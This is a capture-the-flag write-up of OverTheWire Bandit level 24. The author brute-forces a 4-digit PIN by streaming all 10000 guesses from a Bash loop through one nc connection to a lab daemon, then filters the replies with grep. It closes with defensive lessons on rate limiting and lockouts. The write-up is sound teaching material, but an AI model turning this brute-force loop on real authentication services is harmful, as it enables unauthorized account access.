# OverTheWire: Bandit Lvl 24 (Linux): Bandit (2026)

| Field      | Value |
|------------|-------|
| Platform   | OverTheWire |
| Event      | Bandit |
| Date       | 2026-12 |
| Category   | Linux |
| Difficulty | Medium |
| Points     | N/A |
| Solves     | 0 |
| Author     | OverTheWire |
| Solved by  | leeadrian841 |
| Status     | Solved |
| Tags       | Linux, Networking, Brute Force, Bash Scripting |

## TL;DR
Online brute force against a tiny keyspace: a daemon wants the *bandit24* password plus a secret 4-digit PIN, and there are only 10000 PINs. A Bash loop generates every guess and streams them all into one `nc` connection, so the daemon replies with the *bandit25* password when it hits the right one.

## Challenge
> A daemon is listening on port 30002 and will give you the password for *bandit25* if given the password for *bandit24* and a secret numeric 4-digit pincode. There is no way to retrieve the pincode except by going through all of the 10000 combinations, called brute-forcing.
> You do not need to create new connections each time

- Files: None for this level
- Service: `bandit24@bandit.labs.overthewire.org:2220` (online)

## First look
The daemon on port 30002 is a **server** waiting for input. It expects one line: the *bandit24* password, a space, then a 4-digit PIN (`0000` to `9999`). I don't know the PIN, but there are only 10000 of them and the challenge says there's no lockout, so I can send every PIN and let the daemon find the right one.

I am the **client** here, as in Levels 14 and 15: I connect with `nc` and send data. That was the thing to get straight before anything else (see Dead ends).

```bash
ssh bandit24@bandit.labs.overthewire.org -p 2220
Password: {Password for bandit24}

# Get the exact bandit24 password to send; one wrong character fails all 10000 guesses
bandit24@bandit:~$ cat /etc/bandit_pass/bandit24
{Password for bandit24}
```

### Theory
- **Daemon:** a program that runs in the background and waits for connections. On port 30002 it is the server; I connect to it as a client.
- **Listen vs connect:** a server *listens* (`nc -l`, as in Level 20). A client *connects* (`nc host port`). The daemon already listens, so I only connect.
- **Brute force:** trying every possible value until one works. It only works when the keyspace is small and nothing stops repeated guesses.
- **`{0000..9999}`:** Bash brace expansion. It produces every 4-digit number, zero-padded, so `0000 0001 … 9999`: all 10000 PINs.
- **One connection, many lines:** the challenge says I don't need a new connection per guess. Piping all 10000 lines into a single `nc` sends them down one TCP connection, which is far faster than reconnecting each time.

## Dead ends
- Trying to "listen" to the daemon with `nc -l`: nothing happened -> `nc -l` makes *me* a server waiting for someone to connect. The daemon is already the server; I had the roles backwards. I needed to *connect* to it as a client, as in Levels 14 and 15. The word "daemon" tricked me into reaching for the listening tool.
- Thinking about typing PINs in by hand: not feasible -> 10000 guesses can't be entered manually. A loop has to generate them and a pipe has to stream them into one connection.

## Solution
### Step 1: Make a working folder and get the password
I made a folder in `/tmp` for the output, and read the bandit24 password so I could paste it exactly into the loop. One wrong character and all 10000 lines fail.

```bash
bandit24@bandit:~$ mkdir -p /tmp/adrian24
bandit24@bandit:~$ cat /etc/bandit_pass/bandit24
{Password for bandit24}
```

### Step 2: Brute-force every PIN through one connection
The loop prints the password and one PIN per line, 10000 lines, and the pipe streams them all into a single connection to port 30002. I saved the output to a file because 10000 "Wrong" lines scroll past too fast to read.

```bash
bandit24@bandit:~$ for pin in {0000..9999}; do
  echo "{Password for bandit24} $pin"
done | nc localhost 30002 > /tmp/adrian24/out.txt
```

### Step 3: Filter out the "Wrong" lines
Every miss replies `Wrong`. `grep -v "Wrong"` prints every line that is *not* "Wrong", which leaves the daemon's greeting and the one success line with the bandit25 password.

```bash
bandit24@bandit:~$ grep -v "Wrong" /tmp/adrian24/out.txt
I am the pincode checker for user bandit25. Please enter the password for user bandit24 and the secret pincode on a single line, separated by a space.
Correct!
The password of user bandit25 is {Password for bandit25}
```

### If the connection closes too early
Some `nc` builds drop the socket before the daemon finishes replying, so the success line is missed and `grep` finds nothing. Adding a short `sleep` keeps the pipe open a few more seconds so the daemon can answer:

```bash
bandit24@bandit:~$ (for pin in {0000..9999}; do echo "{Password for bandit24} $pin"; done; sleep 5) | nc localhost 30002 > /tmp/adrian24/out.txt
```

## Flag
`Password for bandit25`

## Lessons learned
- Get the client/server roles straight: a daemon already listens, so you *connect* to it. `nc -l` is for when you are the server (Level 20).
- A small keyspace with no limits falls to brute force. 10000 PINs with no lockout or delay is exhausted in a minute or two.
- Generate guesses with a loop and send them down one connection, instead of reconnecting per guess, which the challenge explicitly allows.
- Save noisy output to a file and filter with `grep -v`, instead of watching thousands of lines scroll by.
- The real weakness is not the 4-digit PIN, it is the endpoint accepting 10000 guesses with no rate limiting or lockout (MITRE ATT&CK T1110, Brute Force). The fix is attempt limits and lockouts on the authentication endpoint.

## References
- [nc](https://man.archlinux.org/man/nc.1.en)
- [Bash brace expansion](https://www.gnu.org/software/bash/manual/html_node/Brace-Expansion.html)
- [grep](https://man7.org/linux/man-pages/man1/grep.1.html)
- [Brute-force attack](https://en.wikipedia.org/wiki/Brute-force_attack)
- [MITRE ATT&CK T1110: Brute Force](https://attack.mitre.org/techniques/T1110/)